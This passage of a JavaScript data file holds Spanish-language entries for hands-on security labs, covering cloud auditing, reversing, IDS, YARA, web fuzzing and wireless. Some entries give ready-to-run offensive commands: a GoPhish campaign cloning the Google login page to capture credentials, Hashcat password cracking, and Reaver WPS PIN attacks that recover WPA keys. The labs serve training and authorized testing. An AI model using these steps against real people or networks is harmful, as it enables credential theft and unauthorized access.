    ],
    checks: [
      'shodan init  →  sin errores',
      'shodan search "port:22"  →  resultados',
      'shodan host TU_IP  →  servicios expuestos',
    ],
    usecases: ['Comprobar exposición de tus servicios', 'OSINT en bug bounty', 'Monitoreo continuo de activos'],
    term: [
      { cls: 'dim', text: '[*] Shodan CLI — búsqueda activa' },
      { cls: 'ok', text: '[+] 43.821 resultados encontrados' },
      { cls: 'warn', text: '[!] Tu IP: 88.x.x.x  →  puerto 22 expuesto' },
      { cls: 'warn', text: '[!] Puerto 8080 (panel admin) accesible' },
      { cls: 'ok', text: '[+] Recomendación: cerrar puertos innecesarios' },
    ],
    resources: [
      { name: 'Shodan.io', url: 'https://shodan.io' },
      { name: 'Censys', url: 'https://censys.io' },
    ],
  },

  // ── CLOUD ─────────────────────────────────────────────
  {
    id: 15, title: 'Auditoría AWS con ScoutSuite', level: 'advanced', cat: 'cloud',
    tags: ['cloud', 'AWS', 'auditoría', 'DevSecOps'], xp: 160,
    desc: 'Audita automáticamente la configuración de seguridad de AWS buscando S3 públicos, roles permisivos, grupos de seguridad abiertos y más de 200 checks.',
    problem: 'La mayoría de brechas cloud son por misconfiguraciones. Un S3 público puede exponer datos de millones de usuarios.',
    tools: ['ScoutSuite', 'AWS CLI', 'Prowler', 'CloudMapper'],
    install: `pip install scoutsuite awscli\naws configure\nscout aws`,
    steps: [
      { title: 'Instalar y configurar', desc: 'Necesitas credenciales con permisos de lectura.', code: 'pip install awscli scoutsuite\naws configure' },
      { title: 'Lanzar ScoutSuite', desc: '200+ checks, genera reporte HTML.', code: 'scout aws\n# Con perfil:\nscout aws --profile mi-perfil' },
      { title: 'Analizar reporte', desc: 'Abre scoutsuite-report/report.html.', code: '# Secciones clave:\n# - S3: buckets públicos\n# - IAM: sin MFA, políticas permisivas\n# - EC2: SGs con 0.0.0.0/0' },
      { title: 'Corregir críticos', desc: 'Los hallazgos más comunes y cómo solucionarlos.', code: '# S3 público:\naws s3api put-public-access-block ...\n# MFA root:\naws iam enable-mfa-device ...' },
    ],
    checks: [
      'aws sts get-caller-identity  →  tu cuenta',
      'scout aws  →  sin errores de autenticación',
      'scoutsuite-report/report.html generado',
      'Al menos 1 hallazgo en el reporte',
    ],
    usecases: ['Auditoría de cuentas AWS corporativas', 'Preparación para certificaciones AWS Security', 'Detección de misconfiguraciones en CI/CD'],
    term: [
      { cls: 'dim', text: '[*] ScoutSuite — auditando cuenta AWS' },
      { cls: 'dim', text: '[*] Analizando 12 servicios...' },
      { cls: 'warn', text: '[!] S3: 3 buckets con acceso público' },
      { cls: 'warn', text: '[!] IAM: root sin MFA habilitado' },
      { cls: 'warn', text: '[!] EC2: SG con 0.0.0.0/0 en puerto 22' },
      { cls: 'ok', text: '[+] Reporte: scoutsuite-report/report.html' },
    ],
    resources: [
      { name: 'ScoutSuite', url: 'https://github.com/nccgroup/ScoutSuite' },
      { name: 'Prowler', url: 'https://github.com/prowler-cloud/prowler' },
    ],
  },
  {
    id: 16, title: 'Seguridad en contenedores con Trivy', level: 'intermediate', cat: 'cloud',
    tags: ['cloud', 'Docker', 'DevSecOps', 'contenedores'], xp: 110,
    desc: 'Escanea imágenes Docker en busca de CVEs en paquetes, librerías, configuraciones inseguras y secrets expuestos antes de que lleguen a producción.',
    problem: 'Una imagen Docker puede contener cientos de CVEs críticos. Trivy los detecta integrándose en el pipeline CI/CD.',
    tools: ['Trivy', 'Docker', 'Falco', 'Grype'],
    install: `sudo apt install trivy -y\ntrivy --version`,
    steps: [
      { title: 'Instalar Trivy', desc: 'Disponible como paquete Debian o imagen Docker.', code: 'sudo apt install trivy -y\ntrivy --version' },
      { title: 'Escanear imagen', desc: 'Analiza CVEs en imagen local o remota.', code: 'trivy image nginx:latest\ntrivy image --severity CRITICAL,HIGH nginx:latest' },
      { title: 'Escanear código', desc: 'También escanea repos y secrets.', code: 'trivy fs .\ntrivy fs --scanners secret .\ntrivy config ./terraform/' },
      { title: 'Integrar en CI/CD', desc: 'Falla el pipeline si hay CVEs críticos.', code: '# GitHub Actions:\n- uses: aquasecurity/trivy-action@master\n  with:\n    severity: "CRITICAL,HIGH"\n    exit-code: "1"' },
    ],
    checks: [
      'trivy --version  →  OK',
      'trivy image nginx  →  lista de CVEs',
      'trivy fs .  →  escanea el proyecto',
    ],
    usecases: ['Detectar CVEs antes de producción', 'Auditoría de imágenes del registry', 'Detección de API keys en código'],
    term: [
      { cls: 'dim', text: '[*] Trivy 0.50.x — escaneando nginx:latest' },
      { cls: 'warn', text: '[!] CRITICAL: CVE-2023-44487 (HTTP/2 Rapid Reset)' },
      { cls: 'warn', text: '[!] HIGH: CVE-2024-0727 openssl — 3 findings' },
      { cls: 'ok', text: '[+] MEDIUM: 12 vulnerabilidades' },
      { cls: 'ok', text: '[+] Reporte: trivy-report.json' },
    ],
    resources: [
      { name: 'Trivy Docs', url: 'https://trivy.dev' },
      { name: 'Falco', url: 'https://falco.org' },
    ],
  },

  // ── REVERSE ENGINEERING ───────────────────────────────
  {
    id: 17, title: 'Debugging con x64dbg', level: 'intermediate', cat: 're',
    tags: ['RE', 'reversing', 'Windows', 'debugging'], xp: 145,
    desc: 'Depura ejecutables Windows en tiempo real para entender su comportamiento, bypasear protecciones, analizar packers y desofuscar malware.',
    problem: 'Ghidra analiza estáticamente pero el código real puede diferir por ofuscación. x64dbg permite seguir la ejecución instrucción a instrucción en vivo.',
    tools: ['x64dbg', 'x32dbg', 'PE-bear', 'CFF Explorer'],
    install: `# Descargar: https://x64dbg.com → Download\n# Extraer y ejecutar como Administrador\n# x64dbg.exe (64-bit) o x32dbg.exe (32-bit)`,
    steps: [
      { title: 'Instalar x64dbg', desc: 'Portable — solo descomprime y ejecuta como admin.', code: '# Descargar de https://x64dbg.com\n# Extraer → ejecutar x96launcher.exe' },
      { title: 'Cargar y breakpointear', desc: 'Pon un breakpoint en el entry point.', code: '# File > Open > seleccionar ejecutable\n# F9 para continuar al entry point\n# BP: click derecho > Breakpoint > Set' },
      { title: 'Detectar APIs sospechosas', desc: 'Busca VirtualAlloc, WriteProcessMemory.', code: '# Search > All modules > Intermodular calls\n# Buscar: VirtualAlloc, WriteProcessMemory\n# Poner BP en las llamadas' },
      { title: 'Dump de memoria', desc: 'Extrae el ejecutable desempaquetado.', code: '# Plugin > Scylla\n# Dump from memory\n# Fix imports → guardar PE limpio' },
    ],
    checks: [
      'x64dbg abre sin errores',
      'Breakpoint en EP funciona',
      'API Monitor muestra llamadas WinAPI',
      'Dump de PE empaquetado funciona',
    ],
    usecases: ['Análisis dinámico en VM aislada', 'Bypass de licencias en CTFs', 'Desempaquetar malware ofuscado'],
    term: [
      { cls: 'dim', text: '[*] x64dbg — cargando target.exe' },
      { cls: 'dim', text: '[BP] Entry point: 0x00401000' },
      { cls: 'warn', text: '[!] VirtualAlloc(0x1000, PAGE_EXEC_READWRITE)' },
      { cls: 'warn', text: '[!] WriteProcessMemory → inyección detectada' },
      { cls: 'ok', text: '[+] Payload en 0x02A00000' },
      { cls: 'ok', text: '[+] Dump guardado: unpacked.exe' },
    ],
    resources: [
      { name: 'x64dbg', url: 'https://x64dbg.com' },
      { name: 'OpenSecurityTraining2', url: 'https://opensecuritytraining.info' },
    ],
  },
  {
    id: 18, title: 'Análisis de protocolo con Wireshark', level: 'beginner', cat: 're',
    tags: ['RE', 'redes', 'protocolos', 'análisis'], xp: 65,
    desc: 'Captura y disecciona tráfico de red a nivel de protocolo. Desde HTTP en claro hasta TLS handshakes — la base del análisis forense de red.',
    problem: 'Sin entender los protocolos a nivel de bytes es imposible detectar exfiltración de datos o comunicaciones C2 en el tráfico.',
    tools: ['Wireshark', 'tshark', 'tcpdump', 'Scapy'],
    install: `sudo apt install wireshark tshark -y\nsudo usermod -aG wireshark $USER\nnewgrp wireshark`,
    steps: [
      { title: 'Instalar Wireshark', desc: 'Añade tu usuario al grupo wireshark.', code: 'sudo apt install wireshark tshark -y\nsudo usermod -aG wireshark $USER\nnewgrp wireshark' },
      { title: 'Capturar tráfico', desc: 'Selecciona interfaz y empieza a capturar.', code: 'tshark -i eth0 -w captura.pcap\ntshark -i eth0 -f "tcp port 80" -w http.pcap' },
      { title: 'Filtros de display', desc: 'Filtros potentes para encontrar lo que buscas.', code: 'http\ndns.flags.response == 0\nip.addr == 192.168.1.100\nhttp.request.method == POST' },
      { title: 'Exportar objetos', desc: 'Exporta archivos transferidos vía HTTP.', code: '# File > Export Objects > HTTP\n# Descifrar TLS: Edit > Preferences > TLS > RSA keys' },
    ],
    checks: [
      'wireshark  →  GUI abre sin errores',
      'tshark -D  →  lista interfaces',
      'Captura activa en interfaz de red',
      'Filtros http / dns funcionan',
    ],
    usecases: ['Detectar credenciales en claro (HTTP, FTP)', 'Analizar comunicaciones C2 de malware', 'Troubleshooting de aplicaciones de red'],
    term: [
      { cls: 'dim', text: '[*] Wireshark — captura en eth0' },
      { cls: 'dim', text: '[PKT] 192.168.1.5 → DNS: google.com' },
      { cls: 'warn', text: '[!] POST /login HTTP/1.1 — credencial en claro' },
      { cls: 'ok', text: '[+] user=admin&pass=hunter2 capturado' },
      { cls: 'ok', text: '[+] 1.247 paquetes en 60s' },
    ],
    resources: [
      { name: 'Wireshark Docs', url: 'https://www.wireshark.org/docs/' },
      { name: 'Malware Traffic Analysis', url: 'https://malware-traffic-analysis.net' },
    ],
  },

  // ── SOCIAL ENGINEERING ────────────────────────────────
  {
    id: 19, title: 'Campaña de phishing con GoPhish', level: 'beginner', cat: 'social',
    tags: ['social eng.', 'phishing', 'concienciación'], xp: 85,
    desc: 'Simula campañas de phishing realistas para medir la resistencia de usuarios ante ingeniería social y mejorar la concienciación de seguridad.',
    problem: 'El 85% de los ataques empiezan con phishing. Sin simulacros controlados, no sabes cuántos usuarios caerían en un correo malicioso.',
    tools: ['GoPhish', 'SMTP Server', 'SET'],
    install: `wget https://github.com/gophish/gophish/releases/download/v0.12.1/gophish-v0.12.1-linux-64bit.zip\nunzip gophish*.zip && chmod +x gophish\n./gophish\n# Panel: https://localhost:3333`,
    steps: [
      { title: 'Instalar y arrancar', desc: 'GoPhish es portable — descomprime y ejecuta.', code: './gophish\n# Admin: https://localhost:3333\n# Pass: ver output terminal' },
      { title: 'Crear Email Template', desc: 'Diseña el correo de phishing.', code: '# Email Templates > New Template\n# Usa {{.FirstName}} para personalización\n# Incluye: {{.URL}}' },
      { title: 'Clonar landing page', desc: 'Clona la web real del objetivo.', code: '# Landing Pages > New Page\n# URL to Import: https://accounts.google.com\n# Activa "Capture Submitted Data"' },
      { title: 'Lanzar campaña', desc: 'Configura SMTP y lanza.', code: '# Campaigns > New Campaign\n# Email + Landing Page + Sending Profile\n# Launch Campaign' },
    ],
    checks: [
      './gophish  →  arranca sin errores',
      'Panel admin accesible en :3333',
      'Email de prueba recibido',
      'Click en enlace registrado en dashboard',
    ],
    usecases: ['Test de concienciación en empresas', 'Medir mejora tras formación', 'Identificar usuarios de alto riesgo'],
    term: [
      { cls: 'dim', text: '[*] GoPhish v0.12.1 iniciado' },
      { cls: 'ok', text: '[+] Campaña "Q1-Awareness" → 50 targets' },
      { cls: 'warn', text: '[!] Email abierto: 23/50 (46%)' },
      { cls: 'warn', text: '[!] Click en enlace: 15/50 (30%)' },
      { cls: 'warn', text: '[!] Credenciales capturadas: 8/50 (16%)' },
    ],
    resources: [
      { name: 'GoPhish Docs', url: 'https://docs.getgophish.com' },
      { name: 'SANS Phishing', url: 'https://www.sans.org/security-awareness-training/' },
    ],
  },
  {
    id: 20, title: 'OSINT con Maltego y theHarvester', level: 'intermediate', cat: 'social',
    tags: ['social eng.', 'OSINT', 'reconocimiento'], xp: 105,
    desc: 'Recopila información pública sobre personas, empresas y dominios. Combina Maltego (visual) y theHarvester (emails, subdominios) para perfilar objetivos.',
    problem: 'Antes de cualquier ataque de ingeniería social, el atacante sabe todo. OSINT te muestra qué información tuya está públicamente disponible.',
    tools: ['Maltego', 'theHarvester', 'SpiderFoot', 'Recon-ng'],
    install: `sudo apt install theharvester -y\n\n# SpiderFoot\npip install spiderfoot`,
    steps: [
      { title: 'Instalar theHarvester', desc: 'Preinstalado en Kali. Emails, subdominios, IPs.', code: 'sudo apt install theharvester -y\ntheHarvester -h' },
      { title: 'Reconocimiento de dominio', desc: 'Busca emails, subdominios e IPs del objetivo.', code: 'theHarvester -d empresa.com -b google -l 200\ntheHarvester -d empresa.com -b all -l 100 -f recon.html' },
      { title: 'Maltego CE', desc: 'Visualización de relaciones (gratis).', code: '# Descargar en https://maltego.com/downloads/\n# New Graph > Add Entity: Domain\n# Run All Transforms' },
      { title: 'SpiderFoot', desc: '200+ módulos OSINT automatizados.', code: 'pip install spiderfoot\nspiderfoot -l 127.0.0.1:5001\n# http://localhost:5001' },
    ],
    checks: [
      'theHarvester -d ejemplo.com -b google  →  emails/subdominios',
      'recon.html generado',
      'Maltego CE conecta con servidor',
    ],
    usecases: ['Reconocimiento previo a pentest autorizado', 'Verificar tu huella digital pública', 'Threat intelligence'],
    term: [
      { cls: 'dim', text: '[*] theHarvester — reconociendo empresa.com' },
      { cls: 'ok', text: '[+] Emails encontrados: 23' },
      { cls: 'ok', text: '[+] Subdominios: mail.empresa.com, vpn.empresa.com' },
      { cls: 'warn', text: '[!] admin@empresa.com — en breach haveibeenpwned' },
      { cls: 'ok', text: '[+] Reporte: recon_empresa.html' },
    ],
    resources: [
      { name: 'theHarvester', url: 'https://github.com/laramies/theHarvester' },
      { name: 'OSINT Framework', url: 'https://osintframework.com' },
    ],
  },

  // ── REDES ─────────────────────────────────────────────
  {
    id: 21, title: 'IDS de red con Suricata', level: 'intermediate', cat: 'redes',
    tags: ['redes', 'defensa', 'IDS', 'blue team'], xp: 115,
    desc: 'Despliega un sistema de detección de intrusiones que inspecciona todo el tráfico en tiempo real y genera alertas contra un ruleset de amenazas conocidas.',
    problem: 'Un firewall solo mira puertos y direcciones. Suricata mira el contenido: detecta C2, exfiltración y exploits que pasan por puertos legítimos como el 443.',
    tools: ['Suricata', 'suricata-update', 'Emerging Threats', 'jq'],
    install: `sudo apt install suricata jq -y
sudo suricata-update
sudo suricata -T -c /etc/suricata/suricata.yaml`,
    steps: [
      { title: 'Instalar Suricata', desc: 'Disponible en los repos estándar de Debian/Ubuntu.', code: 'sudo apt install suricata jq -y\nsuricata --build-info | grep -i "af-packet"' },
      { title: 'Actualizar el ruleset', desc: 'Descarga las reglas Emerging Threats Open.', code: 'sudo suricata-update\nsudo suricata-update list-sources' },
      { title: 'Configurar interfaz y arrancar', desc: 'Ajusta la interfaz en af-packet dentro de suricata.yaml.', code: '# /etc/suricata/suricata.yaml → af-packet: - interface: eth0\nsudo systemctl enable --now suricata\nsudo systemctl status suricata' },
      { title: 'Leer alertas EVE JSON', desc: 'Todas las alertas se escriben en formato JSON.', code: 'sudo tail -f /var/log/suricata/eve.json | jq \'select(.event_type=="alert") | {sig: .alert.signature, src: .src_ip, dst: .dest_ip}\'' },
    ],
    checks: [
      'suricata -T -c /etc/suricata/suricata.yaml  →  Configuration provided was successfully loaded',
      'sudo suricata-update  →  reglas en /var/lib/suricata/rules',
      'curl http://testmynids.org/uid/index.html  →  alerta "GPL ATTACK_RESPONSE id check returned root" en eve.json',
      'systemctl status suricata  →  active (running)',
    ],
    usecases: ['IDS perimetral en pfSense / OPNsense', 'Detección de C2 y exfiltración de datos', 'Alimentar un SIEM con alertas de red'],
    term: [
      { cls: 'dim', text: '[*] Suricata 7.0.x — modo IDS en eth0' },
      { cls: 'dim', text: '[*] 38.412 reglas cargadas (ET Open)' },
      { cls: 'warn', text: '[!] ET MALWARE Cobalt Strike Beacon (HTTP)' },
      { cls: 'warn', text: '[!] 192.168.1.44 → 185.220.101.x:443' },
      { cls: 'ok', text: '[+] Alerta escrita en eve.json (severity 1)' },
    ],
    resources: [
      { name: 'Suricata Docs', url: 'https://docs.suricata.io' },
      { name: 'Emerging Threats Rules', url: 'https://rules.emergingthreats.net' },
    ],
  },

  // ── MALWARE ───────────────────────────────────────────
  {
    id: 22, title: 'Detección de malware con reglas YARA', level: 'intermediate', cat: 'malware',
    tags: ['malware', 'threat hunting', 'YARA', 'detección'], xp: 120,
    desc: 'Escribe firmas YARA para clasificar y cazar malware por patrones de bytes, strings y estructura. El lenguaje estándar para describir familias de malware.',
    problem: 'Los antivirus por hash fallan ante cualquier variante nueva. YARA detecta por características estructurales, que sobreviven al reempaquetado.',
    tools: ['YARA', 'yara-python', 'yarGen', 'LOKI'],
    install: `sudo apt install yara -y
pip install yara-python
yara --version`,
    steps: [
      { title: 'Instalar YARA', desc: 'Motor CLI más binding de Python.', code: 'sudo apt install yara -y && yara --version\npip install yara-python' },
      { title: 'Escribir una regla', desc: 'Sección meta, strings y condition.', code: 'cat > apt_downloader.yar <<\'EOF\'\nrule APT_Downloader_Generic {\n  meta:\n    author = "darkroot"\n    description = "Downloader con C2 y persistencia en Run"\n  strings:\n    $ua = "Mozilla/4.0 (compatible; MSIE 6.0)"\n    $c2 = /https?:\\/\\/[0-9]{1,3}(\\.[0-9]{1,3}){3}\\/[a-z]{4,8}/\n    $reg = "Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run" nocase\n  condition:\n    uint16(0) == 0x5A4D and 2 of them\n}\nEOF' },
      { title: 'Escanear archivos y carpetas', desc: 'Recursivo sobre un directorio de muestras.', code: 'yara -r apt_downloader.yar ~/samples/\nyara -r -s apt_downloader.yar sospechoso.bin   # -s muestra los strings que casan' },
      { title: 'Generar reglas automáticamente', desc: 'yarGen extrae strings únicos de un set de muestras.', code: 'git clone https://github.com/Neo23x0/yarGen && cd yarGen\npython3 yarGen.py -m ~/samples/familia_x -o familia_x.yar' },
    ],
    checks: [
      'yara --version  →  4.x',
      'yara apt_downloader.yar muestra.bin  →  imprime el nombre de la regla si coincide',
      'yara -r  →  recorre subdirectorios',
      'python3 -c "import yara"  →  sin error',
    ],
    usecases: ['Threat hunting sobre endpoints y volcados de disco', 'Clasificación de familias de malware', 'Integración con VirusTotal, MISP y Velociraptor'],
    term: [
      { cls: 'dim', text: '[*] YARA 4.5 — escaneo recursivo ~/samples' },
      { cls: 'ok', text: '[+] APT_Downloader_Generic  →  sample_04.exe' },
      { cls: 'ok', text: '[+] Generic_Packer_UPX  →  sample_09.bin' },
      { cls: 'warn', text: '[!] 2 coincidencias en 314 archivos' },
      { cls: 'ok', text: '[+] Reglas exportadas: familia_x.yar' },
    ],
    resources: [
      { name: 'YARA Docs', url: 'https://yara.readthedocs.io' },
      { name: 'Awesome YARA', url: 'https://github.com/InQuest/awesome-yara' },
    ],
  },

  // ── CRIPTO ────────────────────────────────────────────
  {
    id: 23, title: 'Cracking de hashes con Hashcat', level: 'beginner', cat: 'cripto',
    tags: ['cripto', 'hashes', 'Hashcat', 'GPU'], xp: 80,
    desc: 'Recupera contraseñas a partir de sus hashes usando la GPU. Aprende tipos de hash, ataques de diccionario, reglas y máscaras, y por qué el salt y bcrypt importan.',
    problem: 'Las bases de datos filtradas contienen hashes, no contraseñas. Ver cómo se crackean explica por qué MD5 y SHA1 sin salt son inaceptables hoy.',
    tools: ['Hashcat', 'hashid', 'John the Ripper', 'rockyou.txt'],
    install: `sudo apt install hashcat hashid wordlists -y
gunzip -k /usr/share/wordlists/rockyou.txt.gz
hashcat -I`,
    steps: [
      { title: 'Identificar el tipo de hash', desc: 'hashid sugiere el modo; --example-hashes lo confirma.', code: "hashid '5f4dcc3b5aa765d61d8327deb882cf99'\nhashcat --help | grep -i md5" },
      { title: 'Ataque de diccionario', desc: 'Modo 0 = MD5, ataque -a 0 = wordlist.', code: 'hashcat -m 0 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt' },
      { title: 'Ataque con reglas', desc: 'Muta el diccionario (mayúsculas, leet, sufijos).', code: 'hashcat -m 0 -a 0 hashes.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule' },
      { title: 'Ataque de máscara', desc: 'Fuerza bruta dirigida por patrón conocido.', code: "hashcat -m 0 -a 3 hashes.txt '?u?l?l?l?l?d?d?d'   # Xxxxx999" },
    ],
    checks: [
      'hashcat -I  →  dispositivo GPU o CPU detectado',
      'hashcat -m 0 -a 0 --show hashes.txt  →  contraseñas ya crackeadas',
      '~/.local/share/hashcat/hashcat.potfile  →  contiene resultados',
      'hashid de un hash conocido  →  algoritmo correcto',
    ],
    usecases: ['Auditar la política de contraseñas de tu organización', 'Validar la fortaleza del hashing en una app propia', 'CTFs y ejercicios de red team autorizados'],
    term: [
      { cls: 'dim', text: '[*] hashcat 6.2.6 — 1 x NVIDIA (12000 MH/s)' },
      { cls: 'dim', text: '[*] Modo 0 (MD5) — dict rockyou.txt' },
      { cls: 'ok', text: '5f4dcc3b5aa765d61d8327deb882cf99:password' },
      { cls: 'ok', text: '[+] Recuperados: 3/5 hashes (60%)' },
      { cls: 'warn', text: '[!] 2 hashes con salt — requieren modo 10 (md5($pass.$salt))' },
    ],
    resources: [
      { name: 'Hashcat Wiki', url: 'https://hashcat.net/wiki/' },
      { name: 'CrackStation Wordlists', url: 'https://crackstation.net/crackstation-wordlist-password-cracking-dictionary.htm' },
    ],
  },

  // ── WEB ───────────────────────────────────────────────
  {
    id: 24, title: 'Fuzzing web con ffuf', level: 'beginner', cat: 'web',
    tags: ['web', 'fuzzing', 'recon', 'bug bounty'], xp: 75,
    desc: 'Descubre directorios, archivos, subdominios y parámetros ocultos por fuerza bruta con listas de palabras. Base del reconocimiento web y del bug bounty.',
    problem: 'Rutas como /admin, /.git o /backup.zip no están enlazadas pero siguen siendo accesibles. El fuzzing las encuentra antes que un atacante.',
    tools: ['ffuf', 'SecLists', 'gobuster', 'feroxbuster'],
    install: `sudo apt install ffuf seclists -y
ffuf -V`,
    steps: [
      { title: 'Instalar ffuf y SecLists', desc: 'ffuf es un binario Go; SecLists trae los diccionarios.', code: 'sudo apt install ffuf seclists -y\nls /usr/share/seclists/Discovery/Web-Content/' },
      { title: 'Fuzzing de directorios', desc: 'FUZZ es el marcador de posición que ffuf sustituye.', code: 'ffuf -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \\\n  -u https://objetivo.tld/FUZZ -mc 200,204,301,302,401,403 -o dirs.json' },
      { title: 'Fuzzing de subdominios (vhost)', desc: 'Filtra por tamaño de respuesta con -fs.', code: 'ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \\\n  -u https://objetivo.tld -H "Host: FUZZ.objetivo.tld" -fs 0' },
      { title: 'Fuzzing de parámetros', desc: 'Descubre parámetros GET no documentados.', code: "ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt \\\n  -u 'https://objetivo.tld/api?FUZZ=1' -fw 12" },
    ],
    checks: [
      'ffuf -V  →  v2.x',
      'el comando devuelve rutas con códigos 200 / 301 / 403',
      '-o dirs.json  →  archivo de salida generado',
      '-mc y -fs filtran el ruido correctamente',
    ],
    usecases: ['Recon en programas de bug bounty autorizados', 'Descubrir paneles y ficheros de backup expuestos', 'Enumerar parámetros para probar IDOR / LFI'],
    term: [
      { cls: 'dim', text: '[*] ffuf 2.1.0 — https://objetivo.tld/FUZZ' },
      { cls: 'ok', text: '[+] admin                [Status: 301, Size: 178]' },
      { cls: 'ok', text: '[+] .git/HEAD            [Status: 200, Size: 23]' },
      { cls: 'warn', text: '[!] backup.zip           [Status: 200, Size: 4823012]' },
      { cls: 'ok', text: '[+] 3 hallazgos / 30000 requests en 41s' },
    ],
    resources: [
      { name: 'ffuf GitHub', url: 'https://github.com/ffuf/ffuf' },
      { name: 'SecLists', url: 'https://github.com/danielmiessler/SecLists' },
    ],
  },

  // ── FORENSE ───────────────────────────────────────────
  {
    id: 25, title: 'SIEM casero con la ELK Stack', level: 'advanced', cat: 'forense',
    tags: ['forense', 'logs', 'SIEM', 'ELK', 'blue team'], xp: 165,
    desc: 'Centraliza, indexa y visualiza logs de múltiples sistemas con Elasticsearch, Logstash y Kibana. Convierte gigabytes de logs dispersos en investigaciones de minutos.',
    problem: 'Durante un incidente los logs están repartidos en decenas de máquinas y formatos. Sin centralización, reconstruir la línea temporal del ataque es inviable.',
    tools: ['Elasticsearch', 'Logstash', 'Kibana', 'Filebeat', 'Docker Compose'],
    install: `git clone https://github.com/deviantony/docker-elk
cd docker-elk
docker compose up -d`,
    steps: [
      { title: 'Levantar el stack', desc: 'Tres servicios en contenedores. Espera ~2 min al arranque.', code: 'docker compose up -d\ndocker compose ps\n# Kibana → http://localhost:5601 (elastic / changeme)' },
      { title: 'Enviar logs con Filebeat', desc: 'Filebeat recolecta y envía a Elasticsearch.', code: '# filebeat.yml:\n# filebeat.inputs: - type: filestream\n#   paths: [/var/log/*.log, /var/log/auth.log]\n# output.elasticsearch: hosts: ["localhost:9200"]\nsudo filebeat setup && sudo filebeat -e' },
      { title: 'Parsear con Logstash (grok)', desc: 'Extrae campos estructurados de líneas de texto.', code: 'filter {\n  grok { match => { "message" => "%{SYSLOGTIMESTAMP:ts} %{HOSTNAME:host} sshd\\[%{POSINT:pid}\\]: Failed password for %{USERNAME:user} from %{IP:src_ip}" } }\n}' },
      { title: 'Crear dashboards y detecciones', desc: 'Data View + búsquedas KQL + reglas de alerta.', code: '# Kibana → Discover → KQL:\n# event.action:"failed_login" and source.ip:"10.0.0.5"\n# Stack Management → Rules → threshold: > 20 en 5 min' },
    ],
    checks: [
      'curl -u elastic:changeme localhost:9200/_cluster/health  →  status yellow o green',
      'Kibana accesible en :5601',
      'curl localhost:9200/_cat/indices  →  índices con docs.count > 0',
      'una búsqueda KQL devuelve eventos reales',
    ],
    usecases: ['SIEM para homelab y prácticas de blue team', 'Investigación forense de incidentes', 'Detección de fuerza bruta y movimiento lateral'],
    term: [
      { cls: 'dim', text: '[*] docker-elk — 3 servicios levantando' },
      { cls: 'ok', text: '[+] elasticsearch  green  (1 nodo, 12 índices)' },
      { cls: 'ok', text: '[+] kibana  disponible en :5601' },
      { cls: 'warn', text: '[!] 341 eventos "failed_login" desde 10.0.0.5 en 2 min' },
      { cls: 'ok', text: '[+] Regla "SSH brute force" → alerta disparada' },
    ],
    resources: [
      { name: 'docker-elk', url: 'https://github.com/deviantony/docker-elk' },
      { name: 'Elastic Guide', url: 'https://www.elastic.co/guide' },
    ],
  },

  // ── WIFI ──────────────────────────────────────────────
  {
    id: 26, title: 'Ataque y defensa de WPS con Reaver', level: 'intermediate', cat: 'wifi',
    tags: ['wifi', 'wireless', 'WPS', 'WPA2'], xp: 100,
    desc: 'Explota la debilidad del PIN WPS para recuperar la clave WPA2 de tu propio router y comprende por qué desactivar WPS es obligatorio.',
    problem: 'WPS reduce el espacio de búsqueda a ~11.000 combinaciones (PIN de 8 dígitos con checksum). Muchos routers salen de fábrica con WPS activado.',
    tools: ['Reaver', 'Bully', 'Wash', 'Aircrack-ng'],
    install: `sudo apt install reaver aircrack-ng -y
sudo airmon-ng start wlan0`,
    steps: [
      { title: 'Activar modo monitor', desc: 'El adaptador debe soportar modo monitor.', code: 'sudo airmon-ng start wlan0\niw dev  # confirma wlan0mon en modo monitor' },
      { title: 'Buscar APs con WPS', desc: 'wash lista solo puntos de acceso con WPS activo.', code: 'sudo wash -i wlan0mon' },
      { title: 'Ataque Pixie Dust', desc: 'Rápido: explota mala entropía en el WPS del AP.', code: 'sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -c 6 -K 1 -vv' },
      { title: 'Fuerza bruta al PIN (fallback)', desc: 'Si Pixie Dust falla, prueba PINs con retardo.', code: 'sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -c 6 -d 2 -vv' },
    ],
    checks: [
      'sudo wash -i wlan0mon  →  tu AP aparece con WPS Locked: No',
      'reaver muestra progreso del PIN (%)',
      'al terminar: "WPS PIN" y "WPA PSK" en pantalla',
      'tras desactivar WPS en el router  →  el AP desaparece de wash',
    ],
    usecases: ['Verificar si tu router es vulnerable a WPS', 'Justificar la desactivación de WPS en una auditoría', 'Formación práctica en seguridad wireless'],
    term: [
      { cls: 'dim', text: '[*] wash — buscando APs con WPS...' },
      { cls: 'warn', text: '[!] AA:BB:CC:DD:EE:FF  ch6  WPS 2.0  Locked: No' },
      { cls: 'dim', text: '[*] reaver — Pixie Dust attack' },
      { cls: 'ok', text: "[+] WPS PIN: '12345670'" },
      { cls: 'ok', text: "[+] WPA PSK: 'clave_de_mi_router'" },
    ],
    resources: [
      { name: 'Reaver (fork t6x)', url: 'https://github.com/t6x/reaver-wps-fork-t6x' },
      { name: 'Router Security', url: 'https://routersecurity.org' },
    ],
  },

  // ── IoT ───────────────────────────────────────────────
  {
    id: 27, title: 'Auditoría de dispositivos BLE con Bettercap', level: 'advanced', cat: 'iot',
    tags: ['iot', 'BLE', 'Bluetooth', 'hardware'], xp: 155,
    desc: 'Enumera dispositivos Bluetooth Low Energy, mapea sus servicios GATT y prueba lectura/escritura de características sin autenticación en dispositivos propios.',
    problem: 'Muchos wearables, cerraduras y sensores BLE no cifran ni autentican sus características GATT. Cualquiera en rango puede leer datos o enviar comandos.',
    tools: ['Bettercap', 'bluetoothctl', 'nRF Connect', 'gatttool'],
    install: `sudo apt install bettercap bluez -y
hciconfig -a
sudo bettercap`,
    steps: [
      { title: 'Comprobar el adaptador', desc: 'Necesitas un controlador Bluetooth 4.0+.', code: 'sudo apt install bettercap bluez -y\nhciconfig -a   # hci0 debe estar UP RUNNING' },
      { title: 'Enumerar dispositivos BLE', desc: 'Escaneo pasivo de anuncios BLE.', code: '# dentro de bettercap:\nble.recon on\nble.show' },
      { title: 'Mapear servicios GATT', desc: 'Lista servicios, características y sus permisos.', code: 'ble.enum AA:BB:CC:DD:EE:FF' },
